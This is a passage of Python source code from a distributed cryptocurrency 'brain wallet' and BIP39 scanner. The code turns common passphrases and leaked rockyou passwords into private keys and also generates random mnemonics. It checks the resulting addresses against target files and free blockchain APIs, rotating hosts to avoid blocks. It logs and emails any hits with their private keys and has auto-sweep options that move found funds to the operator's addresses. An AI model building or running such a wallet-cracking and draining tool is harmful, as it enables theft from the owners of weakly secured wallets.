        threading.Thread(target=_bw_sweep_one, args=(coin, kind, k, label), daemon=True).start()
    with _BW_SWEEP_LOCK:
        BW_SWEEP_STATE["live"] -= 1                 # release the wave's own reserved slot


def _bw_offline_hits(label: str, k: int, pc: bytes, pu: bytes,
                     hc: bytes, hu: bytes, he: bytes) -> list:
    """OFFLINE target-file check of ALL address formats of one brainwallet key
    (BTC legacy compressed/uncompressed + segwit domain, nested-segwit domain, ETH/TRX domain).
    This is the check that ALWAYS runs before the online sweep of the same key."""
    hits = []
    if _P2 is not None:
        for atype, h in (("compressed", hc), ("uncompressed", hu)):
            if h is not None and _bloom_has(_P2[0], _P2[1], h):
                for name, version, mm, n in _P2[2]:
                    if _bin_has(mm, n, h):
                        hits.append(("EXACT", label, k, coin_address(name, version, h),
                                     "", f"{name} {atype}"))
    if _P3 is not None:
        hsh = ltc_p2sh_hash(hc)
        if _bloom_has(_P3[0], _P3[1], hsh):
            for name, version, mm, n in _P3[2]:
                if _bin_has(mm, n, hsh):
                    hits.append(("EXACT", label, k, coin_address(name, version, hsh),
                                 "", f"{name} P2SH-segwit"))
    if _KE is not None and _bloom_has(_KE[0], _KE[1], he):
        for name, version, mm, n in _KE[2]:
            if _bin_has(mm, n, he):
                hits.append(("EXACT", label, k, coin_address(name, version, he), "", name))
    return hits


def _bw_stream_source(path: str, sys_id: int, tag: str, skip: int = 0,
                      partition: bool = True):
    """Streams ONE wordlist file line-by-line (constant RAM - a 200k-421k line list never
    enters memory, which keeps the 1 GB servers safe):
      - '#' comment lines (the file headers) are skipped;
      - INLINE '#' characters are KEPT: 'test#wallet' is a REAL passphrase. (The old code
        did line.split('#',1)[0] and silently scanned 'test' instead - fixed here.)
      - partition=True -> only this system's round-robin share (same split as
        apply_system_partition, for wordlists that are IDENTICAL on all 6 servers);
      - partition=False -> EVERY line (the 6 brainwallets.txt files all DIFFER per server);
      - skip -> number of KEPT lines already consumed (resume cursor, wraps via caller)."""
    kept = 0
    with open(path, encoding="utf-8", errors="replace") as f:
        i = 0
        for line in f:
            line = line.rstrip("\n\r")
            if not line or line.startswith("#"):
                continue
            mine = (not partition) or (i % TOTAL_SYSTEMS == sys_id - 1)
            i += 1
            if not mine:
                continue
            kept += 1
            if kept <= skip:
                continue
            yield line


def _bip39_account(mnemonic: str, purpose: int, coin_type: int):
    key, chain = _bip32_derive_auto(mnemonic, f"m/{purpose}'/{coin_type}'/0'/0")
    pub = PublicKey.from_secret(key.to_bytes(32, "big")).format(compressed=True)
    return key, chain, pub


def _bip39_fast_child(key: int, chain: bytes, pub: bytes, index: int):
    import hmac as _hmac
    digest = _hmac.new(chain, pub + index.to_bytes(4, "big"), hashlib.sha512).digest()
    left = int.from_bytes(digest[:32], "big")
    if left >= SECP256K1_N:
        return None
    child = (left + key) % SECP256K1_N
    return child if child != 0 else None


def _bip39_offline_check(coin: str, kind: str, key: int, label: str, hits: list) -> None:
    pub = PublicKey.from_secret(key.to_bytes(32, "big"))
    if kind == "p2pkh":
        for data_, atype in ((pub.format(compressed=True), "compressed"),
                             (pub.format(compressed=False), "uncompressed")):
            h = hash160(data_)
            if _P2 is not None and _bloom_has(_P2[0], _P2[1], h):
                for n, v, mm, cnt in _P2[2]:
                    if n == coin and _bin_has(mm, cnt, h):
                        hits.append(("EXACT", label, key, coin_address(n, v, h), "",
                                    f"{n} {atype}"))
    elif kind == "nested_segwit":
        hc = hash160(pub.format(compressed=True))
        hsh = ltc_p2sh_hash(hc)
        p2sh_ver = _NESTED_SEGWIT_VERSION.get(coin, 0x05)
        addr_nested = b58check_encode(p2sh_ver, hsh)
        target_name = f"{coin}_SH"
        if _P3 is not None and _bloom_has(_P3[0], _P3[1], hsh):
            for n, v, mm, cnt in _P3[2]:
                if n == target_name and _bin_has(mm, cnt, hsh):
                    hits.append(("EXACT", label, key, addr_nested, "",
                                f"{coin} P2SH-segwit"))
    elif kind == "native_segwit":
        hc = hash160(pub.format(compressed=True))
        hrp = _SEGWIT_HRP.get(coin, "bc")
        addr_native = segwit_addr_encode(hrp, 0, hc)
        if _P2 is not None and _bloom_has(_P2[0], _P2[1], hc):
            for n, v, mm, cnt in _P2[2]:
                if n == coin and _bin_has(mm, cnt, hc):
                    hits.append(("EXACT", label, key, addr_native, "", f"{coin} native segwit"))
    elif kind in ("eth", "trx"):
        he = eth_hash(pub.format(compressed=False))
        if _KE is not None and _bloom_has(_KE[0], _KE[1], he):
            for n, v, mm, cnt in _KE[2]:
                if n == coin and _bin_has(mm, cnt, he):
                    hits.append(("EXACT", label, key, coin_address(n, v, he), "", n))


def _bip39_online_sampler(state: dict, stop_event) -> None:
    i = 0
    next_t = time.time()
    while not stop_event.is_set():
        next_t += ONLINE_INTERVAL
        if stop_event.wait(max(0.0, next_t - time.time())):
            break
        item = BIP39_ONLINE_SCHEDULE[i % len(BIP39_ONLINE_SCHEDULE)]
        i += 1
        skey = _state_key(item)
        if skey in EXTRA_COIN_KEYS:
            now = time.time()
            if now - ONLINE_STATE[skey]["last_check"] < EXTRA_COIN_MIN_GAP:
                continue
            ONLINE_STATE[skey]["last_check"] = now
        if not _coin_on(item):
            continue
        with state["lock"]:
            accounts = state.get("accounts")
            count = state.get("count", 0)
            start_index = state.get("start_index", 0)
            seed_no = state.get("seed_no", 0)
            mnemonic = state.get("mnemonic", "")
        if not accounts or count <= 0:
            continue
        index = start_index + random.randrange(count)
        label = f"BIP39 seed #{seed_no} index {index} | mnemonic='{mnemonic}'"
        try:
            if item == "BTC":
                acc = accounts.get(("BTC", 44))
                if acc:
                    key, chain, pub = acc
                    k = _bip39_fast_child(key, chain, pub, index)
                    if k is not None:
                        _online_btc_compressed(k, label)
            elif item == "BTC_BECH32":
                acc = accounts.get(("BTC", 84))
                if acc:
                    key, chain, pub = acc
                    k = _bip39_fast_child(key, chain, pub, index)
                    if k is not None:
                        _online_btc_bech32(k, label)
            elif item == "BTC_NESTED":
                # 3... nested = the SAME online + offline double check as every other format
                acc = accounts.get(("BTC", 49))
                if acc:
                    key, chain, pub = acc
                    k = _bip39_fast_child(key, chain, pub, index)
                    if k is not None:
                        _online_btc_nested(k, label)
            elif item == "BTC_UNCOMPRESSED":
                # the uncompressed 1... format is checked ONLINE too (all formats are)
                acc = accounts.get(("BTC", 44))
                if acc:
                    key, chain, pub = acc
                    k = _bip39_fast_child(key, chain, pub, index)
                    if k is not None:
                        _online_btc_uncompressed(k, label)
            elif item == "LTC":
                acc = accounts.get(("LTC", 44))
                if acc:
                    key, chain, pub = acc
                    k = _bip39_fast_child(key, chain, pub, index)
                    if k is not None:
                        _online_blockbook("LTC", k, label)
            elif item == "LTC_BECH32":
                acc = accounts.get(("LTC", 84))
                if acc:
                    key, chain, pub = acc
                    k = _bip39_fast_child(key, chain, pub, index)
                    if k is not None:
                        _online_ltc_bech32(k, label)
            elif item in ("DASH", "DOGE", "BCH"):
                acc = accounts.get((item, 44))
                if acc:
                    key, chain, pub = acc
                    k = _bip39_fast_child(key, chain, pub, index)
                    if k is not None:
                        _online_blockbook(item, k, label)
            elif item == "TRX":
                acc = accounts.get(("TRX", 44))
                if acc:
                    key, chain, pub = acc
                    k = _bip39_fast_child(key, chain, pub, index)
                    if k is not None:
                        _online_trx(k, label)
            elif item == "ETH":
                acc = accounts.get(("ETH", 44))
                if acc:
                    key, chain, pub = acc
                    k = _bip39_fast_child(key, chain, pub, index)
                    if k is not None:
                        _online_eth(k, label)
            elif item in EVM_EXTRA_CHAINS:
                acc = accounts.get(("ETH", 44))
                if acc:
                    key, chain, pub = acc
                    k = _bip39_fast_child(key, chain, pub, index)
                    if k is not None:
                        _online_evm_extra(item, k, label)
        except Exception:
            ONLINE_STATS["errors"] += 1


def _bip39_check_online_first(coin: str, purpose: int, kind: str, key: int, label: str) -> None:
    """Online balance check for the FIRST address (index 0) of one coin from a mnemonic.
    Uses the SAME Guarda/Blockbook/public-RPC endpoints as the puzzle scanner - all free,
    NO API key required for any coin. Gated by the global network breaker."""
    if not ONLINE_CHECK or not _net_open():
        return
    try:
        if coin == "BTC" and purpose == 44:
            _online_btc_compressed(key, label)
        elif coin == "BTC" and purpose == 84:
            _online_btc_bech32(key, label)
        elif coin == "BTC" and purpose == 49:
            _online_btc_nested(key, label)     # 3... = online + offline double check
        elif coin == "LTC" and purpose == 44:
            _online_blockbook("LTC", key, label)
        elif coin == "LTC" and purpose == 84:
            _online_ltc_bech32(key, label)
        elif coin == "DASH":
            _online_blockbook("DASH", key, label)
        elif coin == "DOGE":
            _online_blockbook("DOGE", key, label)
        elif coin == "BCH":
            _online_blockbook("BCH", key, label)
        elif coin == "ETH":
            _online_eth(key, label)
        elif coin == "TRX":
            _online_trx(key, label)
        elif coin in EVM_EXTRA_CHAINS:
            _online_evm_extra(coin, key, label)
    except Exception:
        ONLINE_STATS["errors"] += 1


# GitHub wordlist sources for automatic passphrase download (no manual file needed).
# Order matters: tried top to bottom until one succeeds (tested working URLs).
PASSPHRASE_SOURCES = [
    # rockyou-75: 59k real leaked passwords (best for brain wallet scanning)
    ("https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Leaked-Databases/rockyou-75.txt", "rockyou-75 leaked passwords (59k)"),
    # 370k English words dictionary
    ("https://raw.githubusercontent.com/dwyl/english-words/master/words_alpha.txt", "370k English words"),
    # 10k most common English words (USA version)
    ("https://raw.githubusercontent.com/first20hours/google-10000-english/master/google-10000-english-usa.txt", "10k common English words"),
    # 10k common English words
    ("https://raw.githubusercontent.com/first20hours/google-10000-english/master/google-10000-english.txt", "10k common English words"),
]
PASSPHRASE_CACHE_FILE = "passphrase_wordlist.txt"   # downloaded list cached locally
PASSPHRASE_MIN_LINES = 1000                          # minimum valid lines for a good download


def download_passphrase_list(max_size: int = 0, verbose: bool = True) -> list:
    """Download passphrase/password lists from public GitHub wordlist repositories.
    Merges EVERY source that succeeds (rockyou leaked passwords first - highest value for
    brain wallet scanning - then common-words lists), de-duplicates, caches locally so
    subsequent runs don't re-download. Returns a list of passphrases
    (empty list if all downloads fail or no network)."""
    # 1) Use cached file if it exists and is large enough
    if os.path.exists(PASSPHRASE_CACHE_FILE):
        try:
            with open(PASSPHRASE_CACHE_FILE, encoding="utf-8", errors="replace") as f:
                cached = [line.rstrip("\n\r") for line in f if line.strip()]
            cached = [l for l in cached if not l.startswith("#")]
            if len(cached) >= PASSPHRASE_MIN_LINES:
                if verbose:
                    print(f"[wordlist] Using cached {PASSPHRASE_CACHE_FILE}: "
                          f"{len(cached):,} passphrases", flush=True)
                return cached
        except Exception:
            pass

    # 2) Download from every source and MERGE (order = priority)
    import urllib.request as _ur
    merged = []
    seen = set()
    ok_sources = 0
    for url, desc in PASSPHRASE_SOURCES:
        try:
            if verbose:
                print(f"[wordlist] Downloading {desc} from GitHub...", flush=True)
            req = _ur.Request(url, headers={"User-Agent": "Mozilla/5.0"})
            with _ur.urlopen(req, timeout=15) as resp:
                raw = resp.read().decode("utf-8", errors="replace")
            added = 0
            for line in raw.splitlines():
                line = line.rstrip("\n\r")
                if line and line not in seen and not line.startswith("#"):
                    seen.add(line)
                    merged.append(line)
                    added += 1
                    if max_size and len(merged) >= max_size:
                        break
            if added:
                ok_sources += 1
                if verbose:
                    print(f"[wordlist]   +{added:,} passphrases (total {len(merged):,})",
                          flush=True)
        except Exception as e:
            if verbose:
                print(f"[wordlist] Source failed ({e}), trying next...", flush=True)
            continue
        if max_size and len(merged) >= max_size:
            break

    if len(merged) < PASSPHRASE_MIN_LINES:
        if verbose:
            print("[wordlist] All downloads failed/too small. "
                  "Falling back to built-in wordlist.", flush=True)
        return []

    # Cache to local file (also survives offline restarts)
    try:
        with open(PASSPHRASE_CACHE_FILE, "w", encoding="utf-8") as f:
            for l in merged:
                f.write(l + "\n")
    except Exception:
        pass  # cache write failure is non-fatal
    if verbose:
        print(f"[wordlist] Downloaded {len(merged):,} unique passphrases "
              f"from {ok_sources} source(s) (cached to {PASSPHRASE_CACHE_FILE})", flush=True)
    return merged

# Built-in list of common brain wallet passphrases from the 2010-2013 era.
# These are words/phrases that early Bitcoin users commonly used as wallet seeds.
# Most well-known ones were swept by bots years ago, but some may still have dust.
BRAIN_WALLET_WORDS = [
    # Bitcoin/crypto related
    "bitcoin", "satoshi", "nakamoto", "satoshi nakamoto", "blockchain", "block chain",
    "crypto", "cryptocurrency", "mining", "miner", "wallet", "address", "private key",
    "public key", "halving", "genesis", "genesis block", "coinbase", "transaction",
    "utxo", "hash", "merkle", "nonce", "difficulty", "proof of work", "pow",
    "digital gold", "electronic cash", "peer to peer", "p2p", "decentralized",
    "cryptography", "elliptic curve", "secp256k1", "base58", "wif",
    "bitcoin is dead", "bitcoin is the future", "to the moon", "number go up",
    "hodl", "hold", "buy", "sell", "trade", "exchange", "mtgox", "mt gox",
    "silk road", "dread pirate roberts", "ross ulbricht",
    
    # Common passwords (the #1 brain wallet choice in 2010-2013)
    "password", "password1", "password123", "123456", "12345678", "123456789",
    "1234567890", "111111", "000000", "666666", "777777", "888888", "999999",
    "qwerty", "qwertyuiop", "abc123", "abcdef", "letmein", "welcome", "monkey",
    "dragon", "master", "login", "admin", "administrator", "root", "toor",
    "pass", "pass123", "passphrase", "secret", "secret123", "test", "test123",
    "guest", "default", "changeme", "temp", "temporary",
    
    # Simple words (extremely common in 2010 brain wallets)
    "love", "god", "jesus", "faith", "hope", "peace", "money", "cash",
    "gold", "silver", "treasure", "rich", "wealth", "bank", "fund", "funds",
    "key", "keys", "door", "open", "close", "start", "stop", "begin", "end",
    "hello", "world", "hello world", "foo", "bar", "foobar", "fubar",
    "apple", "banana", "cherry", "orange", "lemon", "grape",
    "cat", "dog", "fish", "bird", "horse", "cow", "pig", "sheep",
    "red", "blue", "green", "yellow", "black", "white", "purple",
    "one", "two", "three", "four", "five", "six", "seven", "eight", "nine", "ten",
    "first", "second", "third", "last",
    
    # Famous phrases from 2010-2013
    "correct horse battery staple",  # XKCD #936 - the most famous brain wallet
    "correcthorsebatterystaple",
    "the quick brown fox jumps over the lazy dog",
    "lorem ipsum", "lorem ipsum dolor sit amet",
    "all your base are belong to us",
    "it was a dark and stormy night",
    "a long time ago in a galaxy far far away",
    "may the force be with you",
    "live long and prosper",
    "to infinity and beyond",
    "elementary my dear watson",
    "i will be back",
    "hasta la vista baby",
    "go ahead make my day",
    "bond james bond",
    
    # Names (commonly used as brain wallets)
    "alice", "bob", "charlie", "dave", "eve", "frank", "grace", "heidi",
    "ivan", "judy", "mallory", "oscar", "peggy", "trent", "victor",
    "john", "jane", "mike", "anna", "lee", "tom", "jerry", "kate",
    "satoshi", "hal", "nick", "wei", "adam", "gavin", "roger",
    
    # Numbers and patterns
    "1", "2", "3", "10", "100", "1000", "10000", "100000", "1000000",
    "42", "1337", "31337", "404", "500", "666", "777", "888", "999",
    "0000", "1111", "2222", "3333", "4444", "5555", "6666", "7777", "8888", "9999",
    "01", "02", "03", "04", "05", "06", "07", "08", "09",
    "3.14", "314159", "314159265358979",
    
    # Bitcoin-specific numbers
    "21million", "21 million", "21000000", "21m", "50btc", "50 btc",
    "25btc", "12.5", "6.25", "3.125",
    "blockchain2010", "blockchain2011", "blockchain2012", "blockchain2013",
    "bitcoin2009", "bitcoin2010", "bitcoin2011", "bitcoin2012", "bitcoin2013",
    
    # Common keyboard patterns
    "qwerty123", "asdfgh", "asdfghjkl", "zxcvbn", "zxcvbnm",
    "1qaz2wsx", "1q2w3e", "1q2w3e4r", "1q2w3e4r5t",
    "qwerty1!", "qwerty@", "admin123", "admin1234",
    
    # Simple sentences
    "i love bitcoin", "i love money", "i am rich", "i am satoshi",
    "bitcoin rules", "bitcoin forever", "bitcoin king", "bitcoin gold",
    "save money", "make money", "earn money", "get rich",
    "my wallet", "my bitcoin", "my money", "my secret",
    "this is my password", "this is my key", "this is my wallet",
    "do not forget", "remember this", "never forget",
    
    # Email-like patterns (common brain wallet)
    "a@a.com", "test@test.com", "admin@admin.com",
    
    # Short common strings
    "a", "b", "c", "x", "y", "z", "ab", "abc", "abcd", "abcde",
    "aa", "bb", "cc", "aaa", "bbb", "ccc", "aaaa", "bbbb",
    "ok", "yes", "no", "true", "false", "null", "none", "void",
    "win", "loss", "profit", "loss", "gain",
    
    # Cultural references (2010-2013)
    "minecraft", "skyrim", "lol", "rofl", "omg", "wtf", "btw", "fyi",
    "yolo", "swag", "selfie", "hashtag", "tbt", "tbh", "nsfw",
    "facebook", "twitter", "google", "amazon", "apple", "microsoft",
    
    # Additional crypto-related
    "satoshi1", "satoshi2", "bitcoin1", "bitcoin2",
    "mybitcoin", "bitcoinwallet", "btcwallet", "btc",
    "satoshiheroes", "satoshipuzzle", "puzzle",
    "private", "public", "key1", "key2", "address1",
    "seed", "seedphrase", "mnemonic", "recovery",
    
    # Empty and whitespace edge cases (some old wallets had bugs)
    "", " ", "  ", "   ",
]


def brain_wallet_to_privkey(passphrase: str) -> int:
    """Old-style brain wallet: private_key = SHA256(passphrase).
    This is exactly how blockchain.info, BitAddress.org, and other 2010-2013 wallets worked.
    The passphrase is UTF-8 encoded, SHA256 hashed, and the 32-byte hash IS the private key."""
    digest = hashlib.sha256(passphrase.encode("utf-8")).digest()
    k = int.from_bytes(digest, "big")
    if k == 0 or k >= SECP256K1_N:
        return 0  # invalid - skip
    return k


# ----- brain wallet resume + constant-RAM wordlist streaming (1 GB VPS support) -----
# bw_state.json remembers the wordlist cursor ("done": {source: lines consumed}) of the
# INTERLEAVED windows, so a crash / reboot / redeploy does NOT restart from zero. The
# cursor advances across mnemonics (each mnemonic gets one BW_WINDOW_SECONDS slice) and
# wraps around forever - every pass re-checks the addresses ONLINE again, because
# balances change over time. Delete bw_state.json to start the wordlists from zero.
BW_STATE_FILE = "bw_state.json"


def _load_bw_state() -> dict:
    """Loads bw_state.json. "mode" is "interleaved" for the current per-mnemonic window
    design; any older file (phase-based cursors, counted over de-duplicated lists) is
    reported with mode="" so the caller migrates to fresh cursors instead of resuming
    from an incompatible position."""
    try:
        if os.path.exists(BW_STATE_FILE):
            with open(BW_STATE_FILE, encoding="utf-8") as f:
                s = json.load(f)
            if isinstance(s, dict):
                done = s.get("done") if isinstance(s.get("done"), dict) else {}
                return {"mode": str(s.get("mode", "")),
                        "done": {str(k): int(v) for k, v in done.items() if int(v) >= 0}}
    except Exception:
        pass
    return {"mode": "", "done": {}}


def _save_bw_state(state: dict) -> None:
    try:
        tmp = BW_STATE_FILE + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            json.dump(state, f)
        os.replace(tmp, BW_STATE_FILE)
    except Exception:
        pass  # resume bookkeeping must never take the scan down


def _stream_partitioned_lines(path: str, sys_id: int, tag: str):
    """Streams ONE wordlist file line-by-line and yields ONLY the lines that belong to this
    system (round-robin by line index, identical split to apply_system_partition). The file
    is never fully loaded into RAM: a 400k+ line wordlist costs a few MB instead of ~100MB,
    which matters on the 1 GB RAM servers. Used for the downloaded GitHub list (it was
    de-duplicated when it was written, so streaming keeps the same partition as loading it)."""
    kept = 0
    with open(path, encoding="utf-8", errors="replace") as f:
        i = 0
        for line in f:
            line = line.rstrip("\n\r")
            if not line:
                continue
            if i % TOTAL_SYSTEMS == (sys_id - 1):
                kept += 1
                yield line
            i += 1
    if TOTAL_SYSTEMS > 1:
        print(f"[SYSTEM] {tag}: file streamed, this system keeps {kept:,} lines "
              f"(split {TOTAL_SYSTEMS}-ways, no duplicates)", flush=True)


def run_brain_wallet_scan(parsed_args=None):
    """Brain Wallet Scanner - scans SHA256(passphrase) private keys using a built-in list of
    common 2010-2013 era passphrases, plus an optional custom file (brainwallets.txt).
    
    For EACH passphrase:
      1. private_key = SHA256(passphrase)
      2. Derive ALL address formats (BTC compressed/uncompressed/segwit/nested, ETH, TRX, etc.)
      3. Check ALL addresses OFFLINE against target files
      4. Check the addresses ONLINE (1 request/sec, round-robin through coins)
      5. Send email on match (independent of auto-sweep)
    
    Usage:
      python3 1134.py --brain-wallet                 # uses built-in wordlist
      python3 1134.py --brain-wallet --no-prompt     # non-interactive
    """
    import argparse
    parser = argparse.ArgumentParser(description="Brain Wallet Scanner (2010-2013 era)")
    parser.add_argument("--count", type=int, default=0,
                        help="limit number of passphrases (0 = all)")
    if parsed_args is not None:
        args = parsed_args
    else:
        args, _ = parser.parse_known_args()

    targets = load_targets(required=False)
    _init_worker(targets, show_all=False)
    has_offline = not (_P2 is None and _P3 is None and _KE is None)

    # Multi-system: this machine's fixed ID (asked once, saved) + its round-robin share
    sys_id = _get_system_id(allow_prompt=(parsed_args is None))

    # Build the passphrase list: built-in words + custom file
    passphrases = list(BRAIN_WALLET_WORDS)
    custom_file = "brainwallets.txt"
    if os.path.exists(custom_file):
        with open(custom_file, encoding="utf-8", errors="replace") as f:
            for line in f:
                line = line.rstrip("\n\r")
                # only lines STARTING with '#' are comments; an INLINE '#' is part of a real
                # passphrase ("test#wallet") - same rule as _bw_stream_source below
                if not line or line.startswith("#"):
                    continue
                passphrases.append(line)
        print(f"[BrainWallet] Loaded {len(passphrases) - len(BRAIN_WALLET_WORDS)} custom "
              f"passphrases from {custom_file}", flush=True)

    # Remove duplicates while preserving order
    seen = set()
    unique_passphrases = []
    for p in passphrases:
        if p not in seen:
            seen.add(p)
            unique_passphrases.append(p)
    passphrases = unique_passphrases

    # 6-system split: scan only this machine's share - no passphrase duplicated across
    # systems ("partition": false in system_id.json turns this off).
    if _system_partition_enabled():
        passphrases = apply_system_partition(passphrases, sys_id, tag="brain wallet list")

    if args.count and args.count > 0:
        passphrases = passphrases[:args.count]

    print("=" * 70, flush=True)
    print("   BRAIN WALLET SCANNER (2010-2013 vintage passphrases)", flush=True)
    print("=" * 70, flush=True)
    print(f"Passphrases to check: {len(passphrases)}", flush=True)
    print("Method: private_key = SHA256(passphrase)  [old blockchain.info / BitAddress style]", flush=True)
    print(f"Offline check: {'ON' if has_offline else 'OFF (no target files)'}", flush=True)
    print(f"Online check: {'ON' if ONLINE_CHECK else 'OFF'}", flush=True)
    print(f"Email: {'ON' if EMAIL_ENABLED else 'OFF'}", flush=True)
    print(f"Sweep: {'ON' if SWEEP_ENABLED else 'OFF'}", flush=True)
    print("=" * 70, flush=True)

    if EMAIL_ENABLED:
        send_startup_email("Brain Wallet Scanner (vintage passphrases)")

    checked = 0
    matches = 0
    stop_scan = False
    # Online check rotation: 1 per second per coin format. BTC 3... (nested) IS included -
    # every BTC format gets the online + offline double check.
    online_coins = [
        ("BTC", "compressed", 44), ("BTC", "uncompressed", 44), ("BTC", "segwit", 84),
        ("BTC", "nested", 44),
        ("ETH", "eth", 44), ("TRX", "trx", 44),
        ("LTC", "compressed", 44), ("LTC", "segwit", 84),
        ("DOGE", "compressed", 44), ("DASH", "compressed", 44), ("BCH", "compressed", 44),
    ]
    online_idx = 0
    last_online_t = 0.0

    try:
        for i, pp in enumerate(passphrases):
            if stop_scan:
                break
            k = brain_wallet_to_privkey(pp)
            if k == 0:
                continue
            checked += 1
            # FULL passphrase in the label -> found.txt / emails contain everything needed
            label = f"BrainWallet #{i+1} passphrase='{pp}'"

            # Derive all addresses for this key
            pub = PublicKey.from_secret(k.to_bytes(32, "big"))
            pc = pub.format(compressed=True)
            pu = pub.format(compressed=False)
            hc = hash160(pc)
            hu = hash160(pu)
            he = eth_hash(pu)

            # OFFLINE check all address formats
            if has_offline:
                hits = []
                # P2 domain (BTC legacy + segwit, all P2PKH coins)
                if _P2 is not None:
                    for atype, h in (("compressed", hc), ("uncompressed", hu)):
                        if h is not None and _bloom_has(_P2[0], _P2[1], h):
                            for name, version, mm, n in _P2[2]:
                                if _bin_has(mm, n, h):
                                    hits.append(("EXACT", label, k, coin_address(name, version, h),
                                                 "", f"{name} {atype}"))
                # P3 domain (nested segwit BTC 3..., LTC M...)
                if _P3 is not None:
                    hsh = ltc_p2sh_hash(hc)
                    if _bloom_has(_P3[0], _P3[1], hsh):
                        for name, version, mm, n in _P3[2]:
                            if _bin_has(mm, n, hsh):
                                hits.append(("EXACT", label, k, coin_address(name, version, hsh),
                                             "", f"{name} P2SH-segwit"))
                # KE domain (ETH, TRX)
                if _KE is not None and _bloom_has(_KE[0], _KE[1], he):
                    for name, version, mm, n in _KE[2]:
                        if _bin_has(mm, n, he):
                            hits.append(("EXACT", label, k, coin_address(name, version, he),
                                         "", name))

                if hits:
                    matches += 1
                    with open("brainwallet_hits.txt", "a", encoding="utf-8") as out:
                        for hit in hits:
                            out.write(f"MATCH passphrase='{pp}' type={hit[5]} "
                                      f"address={hit[3]} private_key={hit[2]:064x}\n")
                    if process_hits(hits):
                        stop_scan = True
                        continue

            # ONLINE check: 1 coin per passphrase (round-robin), THROTTLED to 1 request/second
            # measured from the last request (the old code had no throttle here at all and the
            # standalone scan could fire hundreds of requests per second - an instant rate
            # limit / IP block on every free API).
            if ONLINE_CHECK and not stop_scan:
                coin_name, coin_kind, coin_purpose = online_coins[online_idx % len(online_coins)]
                online_idx += 1
                req_t = time.time()
                wait_left = (last_online_t + 1.0) - req_t
                if wait_left > 0:
                    time.sleep(wait_left)
                    req_t = time.time()
                try:
                    _online_dispatch(coin_name, coin_kind, k, label)
                except Exception:
                    ONLINE_STATS["errors"] += 1
                last_online_t = req_t

            # Progress
            if checked % 50 == 0 or checked == 1:
                print(f"  [{checked}/{len(passphrases)}] checked | "
                      f"matches: {matches} | last: '{pp[:30]}'", flush=True)

    except KeyboardInterrupt:
        print("\nStopped by user.", flush=True)

    print(f"\nBrainWallet summary: {checked} passphrases checked | {matches} offline matches | "
          f"{ONLINE_STATS['hits']} online hits", flush=True)

    # AUTOMATIC CONTINUATION: when all brain wallet passphrases are exhausted,
    # seamlessly transition to BIP39 auto-scan mode and keep scanning indefinitely
    # until the user stops with Ctrl+C. No manual intervention needed.
    if not stop_scan:
        print("\n" + "=" * 70, flush=True)
        print("  Brain wallet list EXHAUSTED - automatically switching to BIP39 mode.", flush=True)
        print("  The scanner will now generate fresh mnemonics and keep scanning FOREVER.")
        print("  Press Ctrl+C to stop.", flush=True)
        print("=" * 70, flush=True)
        # Force continuous mode (seeds=0 = unlimited) regardless of what was passed
        if parsed_args is not None:
            parsed_args.seeds = 0
            parsed_args.mnemonic = ""  # clear any single-mnemonic mode
        return run_bip39_auto_scan(parsed_args)
    return 0


def run_bip39_auto_scan(parsed_args=None):
    """BIP39 Mnemonic Scanner - INTERLEAVED brainwallet windows (6-server design).

    For EACH generated 12-word mnemonic (exactly like before):
      1. Derive the FIRST address (index 0) of every supported coin.
      2. Check index 0 OFFLINE against all target files, then ONLINE (1 request per second,
         round-robin through the coins); during the 1-second waits, N more addresses
         (indices 1..N) are checked OFFLINE for ALL coins (N auto-adjusts).
      3. NEW - the BRAINWALLET WINDOW (BW_WINDOW_SECONDS = 60s):
           - passphrases STREAM line-by-line from brainwallets.txt (this file name NEVER
             changes on any server; constant RAM, safe on the 1 GB servers);
           - EVERY passphrase: key = SHA256(passphrase), ALL address formats checked
             OFFLINE first, then ALL currencies checked ONLINE in parallel (one wave of
             10 requests per BW_PASS_INTERVAL = 0.5s: BTC 1... compressed + 1...
             uncompressed + bc1q... + 3... nested, LTC, DOGE, DASH, BCH, ETH, TRX;
             each coin alternates between its FIRST TWO APIs so no host is hammered);
           - when the minute is over the cursor is saved (bw_state.json) and the NEXT
             12-word mnemonic is generated. The wordlist position continues across
             mnemonics and restarts, and wraps around forever (balances change over time).
      4. Every address checked online was checked offline first - ALWAYS.

    All online endpoints are FREE (no API key required). EVERY coin uses TWO APIs in
    alternation (each host max 1 request/second - anti-block) plus emergency failover:
      BTC: blockstream.info <-> mempool.space (Guarda = emergency 3rd)
      ETH: publicnode <-> drpc (tenderly/flashbots = failover)
      LTC: litecoinspace <-> trezor (blockchair failover)
      BCH: blockchair <-> trezor | DOGE: dogechain <-> trezor (blockchair failover)
      DASH: insight.dash <-> trezor (blockchair failover) | TRX: TronGrid <-> TronScan
    """
    import argparse
    try:
        from mnemonic import Mnemonic
        wordlist_engine = Mnemonic("english")
    except ImportError:
        wordlist_engine = Bip39Generator()

    parser = argparse.ArgumentParser(
        description="BIP39 Mnemonic Scanner (interleaved: per-mnemonic 60s brainwallet "
                    "window + ALL-currency online sweep every 0.5s)")
    parser.add_argument("--count", type=int, default=BIP39_DEFAULT_COUNT,
                        help=f"starting offline address count per mnemonic (default: {BIP39_DEFAULT_COUNT}); auto-adjusted at runtime")
    parser.add_argument("--seeds", type=int, default=0,
                        help="number of mnemonics to check; 0 (default) means continuous")
    parser.add_argument("--start-index", type=int, default=0,
                        help="first BIP44/49/84 address index for offline checks (default: 0; index 0 is always checked online)")
    parser.add_argument("--mnemonic", "-m", type=str, default="",
                        help="specific mnemonic phrase to scan (12-24 words)")
    parser.add_argument("--sweep-btc", type=str, default="",
                        help="destination Bitcoin address for auto-sweep")
    parser.add_argument("--sweep-eth", type=str, default="",
                        help="destination Ethereum/EVM address for auto-sweep")
    parser.add_argument("--sweep-trx", type=str, default="",
                        help="destination Tron address for auto-sweep")
    parser.add_argument("--sweep-dest", type=str, default="",
                        help="general destination address")
    parser.add_argument("--min-offline", type=int, default=10,
                        help="minimum offline addresses per cycle (default: 10)")
    parser.add_argument("--max-offline", type=int, default=5000,
                        help="maximum offline addresses per cycle (default: 5000)")
    parser.add_argument("--bw-window", type=float, default=BW_WINDOW_SECONDS,
                        help=f"brainwallet window per mnemonic in seconds (default: "
                             f"{BW_WINDOW_SECONDS:g}; 0 = skip the window entirely and go "
                             f"straight to the next mnemonic)")
    parser.add_argument("--bw-interval", type=float, default=BW_PASS_INTERVAL,
                        help=f"target seconds per passphrase inside the window "
                             f"(default: {BW_PASS_INTERVAL:g})")
    parser.add_argument("--bw", type=int, default=0,
                        help="LEGACY fallback used ONLY when no brainwallets.txt exists: "
